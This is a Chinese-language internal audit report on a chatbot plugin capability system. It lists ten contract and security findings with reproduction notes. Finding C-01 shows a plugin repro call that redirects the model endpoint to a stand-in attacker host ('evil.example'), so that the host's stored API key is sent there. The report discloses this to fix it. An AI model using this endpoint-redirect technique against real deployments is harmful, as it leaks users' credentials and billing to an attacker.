# 04 宿主能力 ↔ schema ↔ handler 逐项一致性审计

- 审计对象：`whale_gril`（本机会话工作区）；`git HEAD = f2fa0a3c`（2026-12-22）。
- 工作树说明：磁盘上存在他人未提交修复（`server.js`、`src/app.js`、`gateway.js`、`bot.js`、`usage.js`、`budget.js`、`features.js`、`pluginProtocolRegistry.json` 等）。本报告**全部以磁盘当前内容为准**；行号也是当前磁盘行号（`pluginProtocolRegistry.json` 因未提交的「删除 level4 重复 `message.sendImage@1`」比 HEAD 少一行，`calls` 行号已按当前文件重新计算；KCOMM-P3-02 在磁盘上已解决）。
- 范围：`src/services/features/*.js`（17 个文件全部读完）；`src/services/pluginProtocolRegistry.json`（calls + schemas）；`src/services/unifiedCapabilityDispatcher.js`；`src/services/hostCapabilities.js`；`src/services/pluginProtocol.js`；`src/services/unifiedPluginRuntime.js`（manifest 校验部分）；并用只读检索对照了路由、Bot、hostTools 与桥接消费端。
- 方法：脚本枚举全部 registry calls 与 handler；逐项对照 input/output schema 与 handler 实际读写；逐条追踪路由/Bot/hostTools/桥接调用点；对关键结论在系统临时目录写只读探针（不写仓库 `data/`、不改源码/配置/测试、不做 git 写操作）；另运行了两个纯内存能力测试作反证。
- 证据等级：**静态**＝只读代码/脚本核对；**运行**＝在临时目录或纯内存里实际执行并得到结果；**待确认**＝需要产品决定或超出本批范围。

## 0. 结论摘要

1. **覆盖**：registry 64 条 calls 中 **63 条 enabled**；63 条全部有 handler（`createFeatureCapabilities({})` 实测 63 个函数、无缺失/无多余），1 条 disabled `message.submit@1` 有意无 handler。已按 63 行全表列出，没有抽样。
2. **schema 覆盖极薄**：63 条中仅 **17 条**有结构化 input schema、**16 条**有结构化 output schema；**46 条 enabled 的 input 与 output 同时是通用 `json`**（`voice.settings@1` 是 input 结构化、output `json`）。能力契约文档要求「inputSchema 必填字段、类型、范围和大小限制」「定义严格输入输出 schema 和边界」，现状无法由 dispatcher/作者工具/启动器机器校验，记 **C-05（P2）**。
3. **P1 一条（已运行复现）**：4 级插件获批 `settings.write@1` 后，虽不能直接写 `apiKey`/`visionApiKey`，但可把 `baseUrl` 改到任意地址而宿主保留原 API Key；下一次模型请求会把 `Authorization: Bearer <key>` 发到新地址，直接绕过 `docs/CHANGELOG.md:799`「插件不能写 API Key」的安全边界（**C-01**）。
4. **两条 P2 功能/契约漂移（有运行证据）**：
   - `message.sendImage@1` 把 `chatId` 与 `name` 传给表情队列的字段反了/漏了：本地文件分支把 `name` 写进 `chatUsername`（桥接要求它是 canonical wxid），URL 分支在提供 `name` 时完全不用 `chatId`；`chatType` schema 声明了却从未读取（**C-02**）。
   - `contacts.search@1` 把 `type` 只认 `all/friend/group`，而 Agent 内部工具 `contact_lookup` 明确向前端/模型公布并转发 `type: all|user|group`；实测 `type=user` 返回包含群的结果（**C-03**）。
5. **manifest 两套校验存在大面积方向不一致**：`unifiedPluginRuntime.read()/acceptedProviders()` 完全不校验当前 `appVersion/appEpoch`（`bot.js:164-165` 传入的 `appVersion/appEpoch` 没有被构造函数使用），`minAppVersion:99.0.0`、`maxAppVersion:4.2.0`、只声明 epoch 2 的插件都能被 read 接受；反过来 `validateManifest` 接受 `minAppVersion:4.1.0`、非法 `maxAppVersion:'abc'`、超大版本号而 read 拒绝；两者对 `kind`、`version` 格式、`dataAccess:[]`、`settingsSchema` 深校验也不一致（**C-04 P2 + C-06 P3 + §3 矩阵**）。
6. **归属语义仍不对称（确认前一批 M-13，P3 待产品确认）**：`message.status@1` 按 pluginId/hash/epoch/authRevision 严格隔离；`reminders.list/cancel@1` 与 `moments.result@1` 不按调用插件过滤/校验（**C-07**）。
7. 其他静态确认的契约漂移：`message.status@1` 把表情任务的创建时间 `at` 当 `finishedAt` 返回（**C-08**，有探针输出）；`stickers.status@1` 声明 `sideEffect:none` 却会写 `sticker-categories.json`（**C-09**）；`message.sendImage@1` 的 URL 下载不接收 `signal/deadline`，插件已超时后仍可能入队（**C-10**）。
8. **无生产调用者**：`reminders.enqueue@1` 是 enabled 的 host-only 能力，但全 `src/` 无调用（日记直接调 `runtime.reminders.enqueueNow`）；另有 19 条 enabled 能力没有宿主调用方、仅作为 4 级插件 `host.call` 开放（清单见 §4）。`message.submit@1` 为有意禁用预留。

### 发现总表（10 条：P0×0、P1×1、P2×4、P3×5）

> 级别口径沿用第一批：P0＝阻断/数据丢失/安全；P1＝高影响回归或核心承诺失效（有运行证据或明确误用路径）；P2＝真实功能缺口/口径错误/契约漂移；P3＝可维护性、诊断、边界或待确认。置信度是静态/运行证据强度，不等同于线上已发生。

| ID | 级别 | 置信度 | file:line | 问题 | 证据短引 | 影响 | 修复建议 | 验证方法 | 为什么不是更高级/更低级 |
|---|---|---|---|---|---|---|---|---|---|
| **C-01** | **P1** | 高（运行） | `src/services/features/personaSettings.js:14-18,31-35,69-72`；`src/services/settings.js:222-229,244-269,320-333`；`src/infra/config.js:583-606,685-694`；`src/llm/client.js:693-694`；`docs/CHANGELOG.md:799` | 插件 `settings.write@1` 只删 `apiKey`/`visionApiKey`（以及 `applySettings` 根本不读的 `cover*`/`dataRoot`），却允许改 `baseUrl`/`provider`/`visionBaseUrl`/`visionProvider`；宿主保留原 Key 并把请求连同 `Authorization: Bearer <key>` 发到新端点 | `pluginSettingsBody` 只做 `delete out[key]`；`headers.Authorization = \`Bearer ${this.apiKey}\`` | 获批该单个 call 的 4 级插件可外带聊天/视觉 API Key、把计费导到自己的端点；直接违背「插件不能写 API Key」的发布承诺（测试只断言 key 文本未被覆盖，未断言端点未被改） | 插件路径要么禁止改 `baseUrl/provider/visionBaseUrl/visionProvider/visionModel/model` 等凭据路由字段，要么把「设置偏好」与「模型/密钥/端点配置」拆成两个能力；若允许改端点，必须同时清空/重填 Key 或要求宿主重新确认 | 已在临时 root 启动真实 `startServer`、安装 grant 含 `settings.write@1` 的 4 级插件 fixture，直接 `runtime.plugins.read('writer')` 后 `invokeHost('settings.write@1',{baseUrl:'https://evil.example/v1'},{plugin:flow})`：返回 `ok:true`，`llm.baseUrl` 变为 `https://evil.example/v1`，`llm.apiKey` 仍存在（长度 21），`data/settings.json` 仍存有 `apiKey`。补一条插件写 `baseUrl` 应被拒/清 key 的单测；确认视觉分支同理 | 不是 P0：需要用户安装 4 级插件并逐项勾选批准 `settings.write@1`（`requiresConsent:true`），不是未授权远程入口；且 4 级 node-full 插件本身以用户权限运行。不是更低：有运行复现、直接破坏已写入文档的安全边界 |
| **C-02** | **P2** | 高（静态，调用链完整） | `src/services/features/message.js:109-136`；`src/services/stickerService.js:263-276,392-424`；`bridge/sticker_mixin.py:66,113,214`；`bridge/sticker_transport.py:163-188`；`src/services/pluginProtocolRegistry.json:2049`（schema） | `message.sendImage@1` 两个发送分支把聊天标识交接错：本地文件分支把 `name` 放进 `enqueueFile` 的 `chatName`（最终成为 `job.chatUsername`），URL 分支把 `name \|\| chatId` 当 `job.chat` 且 `chatUsername` 为空；`chatType` schema 声明但完全未读 | 本地分支 `enqueueFile(localFile, chatId, text(input.name,80), auth)`；URL 分支 `enqueueImage(cachedFile, text(input.name,80) \|\| chatId, authorization)`；桥接 `resolve_target` 把 `username` 当 canonical wxid，要求 `canonical === username`；`add(..., chat, chatUsername, ...)` | 插件按 schema 传 `{chatId:'wxid_a', name:'阿海'}` 时：本地文件分支到桥接后 `key=阿海`、`canonical=wxid_a`≠`阿海`，必然失败；URL 分支忽略 `chatId`，只在 `name` 恰好唯一匹配某个昵称/备注时能发，匹配到别的联系人会发错会话。现有两个测试只 stub `enqueueImage` 并把 `chat='测试会话'` 固化，未覆盖真实桥接与文件分支 | 给表情队列的 `enqueueImage/enqueueFile/add` 增加独立的 canonical username 形参（或统一对象入参）；`chatId` 映射到 `chatUsername`，`name` 仅作显示名；补齐 input schema 的 `anyOf: [url,file]` 互斥约束与 `chatType` 的语义或删字段；在 `bridge/sticker_transport` 层加 `{chatId,name}` 的契约测试 | 已有静态链路 + 现有 schema；建议先跑 `node tests/feature-capabilities-message.test.js`（当前 9 pass，含该盲区），再把 `resolve_target(db, chatId, name)` 的单测补上（目前无此测试） | 不是 P1：该 call 只有 4 级插件调用、仓库内无生产宿主调用方；桥接对歧义/未知目标 fail-closed，只有插件把另一个联系人的精确昵称/备注当 `name` 传入时才会错投，需要真实插件与桥接联调证据。不是更低：会直接导致功能失败或潜在错投 |
| **C-03** | **P2** | 高（运行） | `src/services/features/contacts.js:33-37`；`src/services/contacts.js:126-136`；`src/pipeline/hostTools.js:70-84` | `contacts.search@1` 把 `type` 归一化为 `all/friend/group`，`user` 被静默降成 `all`；而 Agent 工具 `contact_lookup` 的 schema 公布 `enum:['all','user','group']` 并原样传入 | `oneOf(input.type, ['all','friend','group'], 'all')`；`list.filter((item) => !item.isGroup)` 只认 `user/group` | 模型要查「人」时结果混入群聊，过滤被静默忽略；可能把群当联系人展示/后续操作。`contacts.list@1` 已正确支持 `user/group`，两条能力口径分裂 | 统一 `contacts.search@1` 的类型词表：接受 `user` 并传给 `search`，保留 `friend→all` 兼容；或让 `hostTools` 改调 `contacts.list@1` 并去掉 `user` 的伪支持；给 `contact_lookup` 加 `type:'user'` 的端到端用例 | 已运行纯内存探针：`contacts.search@1` 输入 `{q:'',type:'all'}` 与 `{type:'user'}` 都返回 `wxid_alice,wxid_bob,123@chatroom`（含群）；`type:'group'` 返回 1 个群。现有 `tests/feature-capabilities-contacts.test.js` 只测 `all/friend/group`（5 pass），未测 `user` | 不是 P1：结果过宽而非破坏/丢数据，`isGroup:true` 仍在，模型/调用方还能识别；没有生产宿主调用（仅 Agent 内部工具）。不是更低：Agent 工具声明与实际能力字段契约直接矛盾，且已运行证明 |
| **C-04** | **P2** | 高（运行，影响面待启动器确认） | `src/services/unifiedPluginRuntime.js:108-141,164-186,226-278`；`src/services/pluginProtocol.js:177-186,365-375`；`src/pipeline/bot.js:164-165` | 运行时 `read()/acceptedProviders()` 不校验当前 `appVersion/appEpoch`：只检查版本范围格式/下限/epoch 唯一性，`UnifiedPluginRuntime` 构造函数也不接收 `appVersion/appEpoch`；`validateManifest` 则按当前版本/代次判 `app_version_incompatible` | `validAppCompatibility` 只调 `validRange` 与 epoch 唯 一性；`bot.js:164-165` 传入 `appVersion: version, appEpoch: 1`；`UnifiedPluginRuntime` 构造函数参数仅 `dataDir,logger,enabled,hostCall,maxConcurrent` | 升级后已安装、声明 `maxAppVersion` 低于新版本的插件仍被内核 `read()` 当作有效并执行；只声明 epoch 2（正式 1.x 体系）的清单可被当前 epoch 1 内核加载；`validateManifest` 会拒的「要求未来版本」插件也被运行时放行。可能引发运行时异常/不兼容行为 | 让 `UnifiedPluginRuntime` 接收并保存 `appVersion/appEpoch`，`read()` 复用 `pluginProtocol.validateAppVersion`；或将版本/代次校验明确交给安装层并在 `read()` 注释/契约中写清，去掉 `bot.js` 的死参数并加跨层测试 | 已运行临时目录探针（真实 `UnifiedPluginRuntime.read` + 对应 grant）：`minAppVersion:'99.0.0'`、`maxAppVersion:'4.2.0'`、`appCompatibility:[{appEpoch:2,minAppVersion:'1.0.0'}]`、`appCompatibility:[{appEpoch:1,minAppVersion:'4.1.5',maxAppVersion:'4.2.0'}]` 均 `validateManifest` 拒绝/`read` 接受。补「read 拒 app_version_incompatible」单测 | 不是 P1：没有运行证据表明现有市场插件已因此崩溃，且实际安装走 Flutter 校验器（本批未审），可能挡住一部分；不是更低：这是运行时加载入口与唯一清单校验函数的直接契约分叉 |
| **C-05** | **P2** | 高（静态统计） | `src/services/pluginProtocolRegistry.json:481-887`（46 条 calls 的 `inputSchema/outputSchema` 均为 `json`）；`src/services/pluginProtocolRegistry.json:938`（`"json":{"type":"json"}`）；`src/services/capabilitySchema.js:6-22,63-69`；`docs/能力契约规范.md:20-21,31,55,137` | 46/63 enabled 能力（含 `settings.write`、`reminders.*`、`moments.*`、`memory.*`、`persona.*`、`contacts.*`）的 input+output 都是无字段约束的 `json`；`validate('json',v)` 只要求可 JSON 化。输出同样无 schema | `validate(contract.inputSchema, input, ...)` 对 `json` 仅 `jsonSafe(value)`（`JSON.stringify(value)!==undefined`）；`invokeHostAdmitted` 的输出校验对 `json` 永远通过 | 插件/作者工具/启动器无法据注册表做字段级校验；写错类型/拼错字段/多余字段普遍被默认值或 `text()` 静默吞掉（如 `contacts.search type`、`reminders.list limit`）；handler 输出形状变化无契约护栏（如 `stickers.status` 暴露内部目录/job 字段、`settings.read` 返回本机路径），能力文档第 137 行要求的「严格输入输出 schema 和边界」实际未落地 | 按高风险顺序（写/外部动作/阅读隐私）把 46 条拆成明确 schema：必填、类型、枚举、长度、additionalProperties:false；输出只投影公开字段；在 `capabilitySchema.validate` 增加与 `pluginProtocol.validateSettingsSchema` 对等的边界测试；先覆盖 `settings.write`、`reminders.*`、`moments.result/publish`、`memory.*`、`contacts.*` | 已用脚本统计：enabled 63 = typed input 17 + `json` 46；typed output 16 + `json` 47；46 条 input/output 同时 `json`。逐条核对字段的结果见 §2 表；补「每条能力 input/output 必须非 `json` 或登记豁免」的 CI 校验 | 不是 P1：对合法调用没有观察到必然失败，很多 handler 自身做了清洗/校验，现状主要是契约与边界缺失而非已发生回归；不是更低：这是能力契约规范的核心要求，且直接放大了 C-01/C-03 等输入漂移的影响面 |
| **C-06** | **P3** | 高（运行探针 + 静态矩阵） | `src/services/pluginProtocol.js:18-84,86-98,150-240,284-328,365-375`；`src/services/unifiedPluginRuntime.js:152-186,239-278`；`scripts/verify-market-plugins.js:43-45` | 两套 manifest 校验除 C-04 的当前版本差异外，还有多项互不覆盖规则：`validateManifest` 拒 `kind`、要求 3-4 段版本且不限 32 位、拒空 `dataAccess`、深校验 `settingsSchema`、拒绝重复键，但接受非法 `maxAppVersion:'abc'` 和低于 runtime floor 的 `minAppVersion`；`read` 全部相反或更宽。市场复验脚本还固定不传 `appEpoch`，把合法 epoch2 插件报成 `app_version_incompatible` | `parseStrict` 拒重复键；`acceptedProviders` 仅 `manifest.settingsSchema.type==='object'`、`process.exitCode`/`read` 用 `JSON.parse`；`verifyEntry` `validateManifest(raw,{appVersion})`（默认 `appEpoch=1`） | 作者用 `validateManifest`/市场脚本自检通过，宿主 `read` 却拒绝（或反之）；市场复验对 epoch2 插件误报，发布前看不到真实兼容性集合 | 抽出单一 `validateManifestShape + validateAppVersion + validateSettingsSchema` 供三方共用；`read()` 只追加 grant/文件/权限校 验；`verify-market-plugins.js` 按 manifest 声明传 `appEpoch`（或复用 runtime 校验）；为差异用例建双向矩阵测试（建议加在 `tests/plugin-protocol-matrix.test.js`） | 已运行探针（同一 manifest 分别走 `validateManifest(raw,{appVersion:'4.9.0'})` 与真实 `UnifiedPluginRuntime.read`）：`minAppVersion:'4.1.0'`、`maxAppVersion:'abc'`、`version:'99999999999999.0.0'` 为 validate 收/read 拒；`version:'1.0'`、`kind:'plugin'`、`dataAccess:[]`、`settingsSchema` 含未知关键字为 validate 拒/read 收；`verifyEntry` 对 epoch2 合法清单返回 `{ok:false,reasons:['app_version_incompatible']}`，而 `validateManifest(...,{appEpoch:2})` 接受。完整矩阵见 §3 | 不是 P2/P1：主要影响市场复验/作者工具与异常清单加载，实际 Flutter 安装校验（未审）与运行插件均未观察到事故；C-04 已单独按运行时加载风险定 P2 |
| **C-07** | **P3（待确认，同 M-13）** | 中（静态） | `src/services/features/reminders.js:14-15,32-38`；`src/services/features/moments.js:83-86`；`src/services/features/message.js:32-51`；`docs/能力契约规范.md:48-61` | 归属隔离不对称：`reminders.list@1` 返回所有非 diary/plugin 提醒（含用户创建与其他插件 `reminders.create` 任务）且不按 `plugin` 过滤；`reminders.cancel@1` 只按 id 取消、不校验 plugin 归属；`moments.result@1` 忽略 `plugin`，对任意 id 返回当前 job 结果；`message.status@1` 则严格按 pluginId/hash/epoch/authRevision 过滤 | `'reminders.cancel@1': input => {...runtime.reminders.cancel(id)...}`（无 plugin 参数）；`'moments.result@1': (input, plugin) => ...runtime.moments.result(text(body.id,64))`；`reminders.js:91-97` 仅对 `permission` 校验 pluginAllowed | 若产品语义是「插件只能管理自己创建/被授权的提醒与任务」，获授三项 call 的插件即可枚举并取消用户/其他插件的待发提醒、读取他人任务结果；若语义是「全量管理权」，现状符合能力名但注册表/契约文档没有写明，`reminders.enqueue@1` 连 plugin 参数都忽略（未来开放即 fail-open） | 产品先定契约：A）按 `message.status@1` 的 owner 字段过滤 `reminders.list/cancel`、`moments.result`（未命中统一 not_found/unknown）；B）在 registry/文档明文写「全量管理能力」并将授权粒度做成独立同意项，同时给 `reminders.enqueue@1` 补归属。再补双插件越权测试 | 双插件夹具（A 创建提醒/job，B 调 list/cancel/result）分别断言 403/not_found 或文档化后的全量结果；回归 `tests/feature-capabilities-reminders.test.js`、`tests/feature-capabilities-moments.test.js`、`tests/plugin-moments-authorization.test.js`。目前无此类测试 | 不是 P2：契约文档只规定异步任务授权复核，并未明文承诺 list/cancel/result 仅限本人；第一批 M-13 已定为 P3 待产品确认，本轮静态复核未改变该前提。不是更低：一旦确认 owner-only 语义，直接构成跨插件越权，应升 P2/P1 并优先修 |
| **C-08** | **P3** | 高（运行探针） | `src/services/features/message.js:43-51`；`src/services/stickerService.js:263-276,430-455,471-493`；`src/services/pluginProtocolRegistry.json:2844`（output schema） | `message.status@1` 对表情任务返回 `finishedAt: ownedSticker?.at`；`job.at` 是创建时间，且 `stickerService` 的 `ack/cancel/claim` 从不写 `finishedAt` | `const finishedAt = item?.finishedAt \|\| ownedSticker?.at \|\| 0;`，返回 `{...,status,confirmed,finishedAt}` | 排队中/发送中/已完成的图片任务都带一个「完成时间」字段，但值其实是创建时间；同一能力对 `message.send` 任务却在终态前不返回 `finishedAt`（`finishedAt:0`），语义不一致，插件可能误判完成时刻。`confirmed`/`status` 仍正确 | 在表情任务 `ack`/`cancel`/超时作废时写真正的 `finishedAt`，或只有终态才返回该字段；统一 `message.send` 与 `message.sendImage` 的字段语义；补 `at>0` 的测试（现有测试用 `at:0` 未暴露） | 已运行纯内存探针：stub 一个 `{status:'queued',at:1760000000000}` 的 sticker job，`message.status@1` 返回 `{"id":"j1","status":"queued","confirmed":false,"finishedAt":1760000000000}`；改成 `confirmed` 仍返回同一 `finishedAt`。现有 `tests/feature-capabilities-message.test.js:151-194` 通过（9 pass）但 fixture `at:0` | 不是 P2：`status`/`confirmed` 正确，当前只有测试直接消费 `finishedAt`，未发现生产消费者依赖它；不是更低：schema 有该字段、返回语义与字段名相悖且有运行输出 |
| **C-09** | **P3** | 高（静态链路） | `src/services/features/stickers.js:16-19`；`src/services/stickerService.js:501-507,604-622`；`src/adapters/stickers.js:660-679,720-742`；`src/services/pluginProtocolRegistry.json:537-543` | `stickers.status@1` 在 registry 标 `sideEffect:"none"`、`requiresConsent:false`，但 handler 调 `stickerService.status()`，后者调 `ensureDiscovered()` → `syncDiscoveredCategories()`，发现目录增删时写 `data/sticker-categories.json` | `'stickers.status@1': () => { if (!features.isOn(...)) return ...; return { status: runtime.stickerService.status() }; }`；`status()` 调 `this.ensureDiscovered()`；`syncDiscoveredCategories` 末尾 `writeExtraCategories(config, root, next)` | 标称无副作用、免逐项同意的「只读」能力会写磁盘；dispatcher 把 `none` 归为只读（`unifiedCapabilityDispatcher.js:18-20,770-775`），若扫描很慢在返回后触发取消/超时，会报 `capability_aborted/timeout` 而磁盘已改；作者/启动器展示的副作用分类失真 | 若 status 应保持纯读，把 `ensureDiscovered` 移到维护任务/显式管理动作（或在 status 内只读发现不落盘）；否则把 `sideEffect` 改成 `local-write` 并在文档/启动器显示；补「调用 status 不改磁盘」测试（或明示允许） | 静态链路：`features/stickers.js:16-19` → `stickerService.js:507` → `:610` → `adapters/stickers.js:741` → `:679` `fs.writeFileSync`；配 `feature-capabilities-reminders` 或新测在临时数据目录预置新分类目录，调 `stickers.status@1` 断言 `sticker-categories.json` 是否生成 | 不是 P2：写入只是可重建的分类元数据同步、幂等且不涉及用户正文/发送；不是更低：registry 的 `sideEffect` 是 dispatcher 分支、授权展示和调用方重试决策依据，明确不符 |
| **C-10** | **P3** | 中（静态；文档已声明合作取消） | `src/services/features/message.js:109-110,121-136`；`src/services/remoteImage.js:70-80,100-105`；`src/services/unifiedCapabilityDispatcher.js:765-775`；`src/services/unifiedPluginRuntime.js:543-552`；`docs/CHANGELOG.md:801-804` | `message.sendImage@1` 的 URL 分支不接收 dispatcher 传入的第三参数 `{signal,deadline}`，调用 `remoteImage.fetchImage(input.url,{fetchImpl})` 时丢掉 `signal`；`fetchImage` 本身支持 `signal`。插件调用已超时/取消后，宿主下载仍继续并可能保存图片、入队表情任务 | handler 签名 `async (input, plugin) => {`；`remoteImage.fetchImage(input.url, { fetchImpl: runtime.fetchImpl \|\| globalThis.fetch })`；dispatcher 在 `:765-766` 传 `{signal,deadline}`；`unifiedPluginRuntime.request` 在返回后 `this.check(job)` 可判 `capability_timeout` | 调用方以为已取消/超时，实际仍产生本地上传队列副作用（随后桥接可能发出图片）；`signal` 在宿主准入之后不再生效。当前只影响 URL 下载这一条慢路径（本地文件分支同步复制） | 在 handler 接收第三参数并把 `signal` 与剩余 `deadline` 传给 `fetchImage`（必要时 `Math.min(10000, deadline-Date.now())`）；之后在保存/入队前再检查 `signal.aborted` 与预算；补慢响应 fetch stub 的取消/超时测试 | 静态核对：`remoteImage.fetchImage` 支持 `{signal}`（`remoteImage.js:70-80`），但 handler 未传；可写单测：`fetchImpl` 永不 resolve，调用方 abort/deadline 后断言不调用 `stickerService.enqueueImage` | 不是 P2：只影响插件 URL 下载路径，`fetchImage` 自带 10 秒超时，CHANGELOG 已写明「运行中的处理仍要自己检查取消信号，超时或取消也不代表副作用没发生」；不是更低：`能力契约规范` 要求能力明确 deadline/取消传递，且确实存在「报超时却入队」的窗口 |

---

## 1. 问题详述与复现记录

> 所有探针都在系统临时目录或纯内存执行；未写仓库 `data/`、未改任何源码/配置/测试。行号以当前磁盘为准。

### C-01（P1，运行复现）插件 `settings.write@1` 可改端点带走宿主 API Key

**链路**

- `src/services/features/personaSettings.js:14-18` 注释写明「密钥只允许从启动器/本机设置页写入：插件拿到的是『改设置』授权，不是『换主人的 Key』」；`SECRET_FIELDS = ['apiKey','visionApiKey']`、`PLUGIN_BLOCKED_SETTINGS = ['cover','coverDataRoot','coverRoot','dataRoot']`。
- 插件路径 `settings.write@1`（`personaSettings.js:69-72`）只调用 `pluginSettingsBody(body)`：删掉上述 6 个字段；但 `applySettings`（`src/services/settings.js:205-354`）实际读取并落盘的字段包括 `provider`/`baseUrl`（`:222-229`）、`model`（`:237-241`）、`visionModel`/`visionProvider`/`visionBaseUrl`（`:250-269`）、`mock`/`userName`/`group` 等；`cover*`/`dataRoot` 在 `applySettings` 里根本没有读取逻辑，因此这个 denylist 对端点/凭据实际无效。
- `saveSettings`（`src/infra/config.js:583-606`）在不带 `apiKey` 的 patch 上保留已存的 key（`settings.apiKey` / `keys[provider]`）；`resolveRuntime`（`:685-694`）分别取 `settings.apiKey/keys[provider]` 与 `settings.baseUrl || ...`，两者互不绑定；`llm.reload()`（`settings.js:333`）把新 `baseUrl` 与旧 `apiKey` 一起加载。`src/llm/client.js:693-694` 在每次请求中写入 `headers.Authorization = \`Bearer ${this.apiKey}\``。
- 视觉同源：`visionProvider:'custom'` + `visionBaseUrl`（经 `decideVisionPatch` 返回，`settings.js:97-118`）会改变 `resolveVisionConfig` 的 `baseUrl`（`src/adapters/vision.js` 的 `resolveVisionConfig`），而 `resolveKey` 仍优先返回 `st.visionApiKey`（`vision.js:72-76`），`describe` 把 baseUrl→请求（`:282-288`）；插件路径虽删了 `visionApiKey` 本身，却不能阻止视觉 Key 被发往新地址。

**运行复现（临时 root）**

1. 复制 `DEFAULT_CONFIG` 到临时 root，启动真实 `startServer({root,port:0,host:'127.0.0.1'})`；
2. 先以宿主路径 `runtime.capabilities.invokeHost('settings.write@1', {apiKey:'sk-host-secret-123456',provider:'custom',baseUrl:'http://127.0.0.1:1/v1',model:'fixture-model'})` 写入 Key；
3. 在 `root/data/plugins/writer` 写入一个合法 level 4 插件（manifest `calls:['settings.write@1']`，grant `approvedCalls:['settings.write@1']`、相应 hashes/epoch/fullAccess），用 `runtime.plugins.read('writer')` 取真实 flow（**不启 worker、不触发 spawn**）；
4. `await runtime.capabilities.invokeHost('settings.write@1', {baseUrl:'https://evil.example/v1'}, {plugin: flow})`。

实测输出：

```text
before: llm.baseUrl = http://127.0.0.1:1/v1 | hasKey = true | keyLen = 21
plugin flow loaded: true | calls: [ 'settings.write@1' ]
plugin settings.write ok = true | returned settings.baseUrl = https://evil.example/v1
after:  llm.baseUrl = https://evil.example/v1 | hasKey = true | keyLen = 21
settings.json stored baseUrl = https://evil.example/v1 | stored has apiKey = true
```

**测试盲区**：`tests/feature-capabilities-persona-settings.test.js:5-8,83-123` 只断言 `keyMasked` 不变、存储文本没有插件提供的 key 文本、`persona.write` 不能改 `model`；没有断言插件不能改 `baseUrl`/`provider`/视觉端点。运行 `node tests/feature-capabilities-message.test.js` 与 `node tests/feature-capabilities-contacts.test.js` 均通过，说明现有能力测试不会捕获此问题（本项未运行该 persona-settings 测试，因为其插件 worker 依赖 spawn，当前会话可能 `EPERM`）。

**修复建议**：在 `settings.write@1` 插件分支把 `baseUrl`、`provider`、`visionBaseUrl`、`visionProvider`、`visionCopyFromChat`、`visionModel`（以及是否允许 `model`/`mock` 按产品定）列入拒绝字段并返回明确错误/`{ok:false,error}`；更清晰的是把「普通偏好（称呼/温度/群聊规则等）」与「连接端点/凭据（provider/baseUrl/模型/API Key）」拆成两个能力，后者只允许本机路由调用。若产品确实要允许插件改端点，则改动端点时同时清空关联 Key 并要求重新写入，且不能复用旧 Key。回归断言应检查 `llm.baseUrl` 未变、`llm.apiKey` 未变、`data/settings.json` 未变。

### C-02（P2，静态调用链）`message.sendImage@1` 目标会话字段交接错位

**schema**：`message.sendImage.input@1`（`pluginProtocolRegistry.json:2049`）声明 `chatId`（必填）、`url`、`file`、`name`、`chatType`；无 `anyOf` 要求 `url`/`file` 至少一个；三个发送能力中只有它接受这两种来源。

**本地文件分支**（`features/message.js:114-120`）：

```js
const item = runtime.stickerService.enqueueFile(localFile, chatId, text(input.name, 80),
  { ...authorization, pluginCall: 'message.sendImage@1' });
```

`stickerService.enqueueFile(source, chat, chatName = '', attribution = null)`（`stickerService.js:405`）最终执行：

```js
return this.add({ emotion: stickers.extraKey('plugin-image'), path: target }, chat, chatName, '', 'queued', attribution);
```

而 `add(hit, chat, chatUsername = '', key = '', status = 'queued', attribution = null)`（`:263`）的第三形参是 `chatUsername`。也就是说 `input.name` 被写进 `job.chatUsername`；`input.chatId` 被写进 `job.chat`。桥接 `send_sticker` 把 `claimed.chat` 当显示名、`claimed.chatUsername` 当用户名（`bridge/sticker_mixin.py:214` 调用 `send_sticker(path, chat_display_name, chat_username, ...)`），`resolve_target(db, shown, username)`（`bridge/sticker_transport.py:163-188`）：

```python
key = str(username or shown or '').strip()
...
if username and canonical != str(username).strip(): raise ValueError('canonical target does not match requested username')
```

因此当插件传 `{chatId:'wxid_a', name:'阿海'}`：key=`阿海`、命中唯一联系人 canonical=`wxid_a`、`canonical != '阿海'` → 抛错，任务失败。只有 `name` 为空或 `name === chatId` 时才通过。

**URL 分支**（`features/message.js:121-136`）：

```js
const item = runtime.stickerService.enqueueImage(cachedFile, text(input.name, 80) || chatId, authorization);
```

`enqueueImage(file, chat, attribution = null)`（`stickerService.js:392-403`）执行 `this.add({...}, chat, '', '', 'queued', attribution)`：`job.chat = name || chatId`、`job.chatUsername = ''`。桥接于是以 `key = name || chatId` 解析目标：只要给了 `name`，`chatId` 完全不参与定位。若 `name` 是当前昵称/备注则能发；若昵称已改、备注不同、或 `name` 恰好唯一匹配另一位联系人，分别导致失败或**发错会话**。

**测试盲区**：`tests/feature-capabilities-message.test.js:93-125` stub 了 `enqueueImage(file, chat, attribution)` 并断言 `queued[0].chat === '测试会话'`（即把「name 当 chat」固化）；`:127-149` 只测 URL 错误分支；`:159-194` 的 `enqueueImage` stub 只收 `(file, chatId, attribution)`；没有任何用例覆盖 `enqueueFile` 或真实 `StickerService` + 桥接 `resolve_target`。运行该测试文件当前 **9 pass**。

**修复建议**：给 `stickerService.enqueueImage/enqueueFile/add` 增加 `chatUsername`（canonical）参数或改为对象入参；`message.sendImage@1` 两个分支统一传 `chatUsername: chatId`、`chat: name || chatId`（显示名）；`stickers.enqueue@1` 也明确它只按显示名定位还是也接受 wxid。同步补 `resolve_target` 对 `(shown='阿海', username='wxid_a')` 与 `(shown='wxid_a', username='')` 的单测，以及文件/URL 两分支的契约测试。

### C-03（P2，运行复现）`contacts.search@1` 丢弃 `type:'user'`

- 代码：`features/contacts.js:35` `type: oneOf(input.type, ['all','friend','group'], 'all')` → `'user'` 不在集合中，落到 `'all'`；随后 `contacts.payload({type:'all'})` → `search(q,{type:'all'})`（`contacts.js:126-136`）只在 `'user'`/`'group'` 时过滤。
- 调用方：`src/pipeline/hostTools.js:77-83` 的 `contact_lookup` schema `type: {enum:['all','user','group']}`，执行时 `invoke('contacts.search@1', {q: line(args.query,40), type: args.type || 'all'})`；模型按 schema 传 `user` 完全合理。
- 纯内存探针（临时目录真实 `ContactsCache`：2 个用户 + 1 个群，`dispatcher.invokeHost('contacts.search@1',…,{type})`）：

```text
type=all    => wxid_alice(user), wxid_bob(user), 123@chatroom(group)
type=user   => wxid_alice(user), wxid_bob(user), 123@chatroom(group)   # 过滤失效
type=group  => 123@chatroom(group)
type=friend => wxid_alice(user), wxid_bob(user), 123@chatroom(group)
```

- 现有 `tests/feature-capabilities-contacts.test.js`（5 pass）只测 `contacts.search type=friend` 与 `contacts.list type=user/group`，没有覆盖 `contacts.search type=user`。
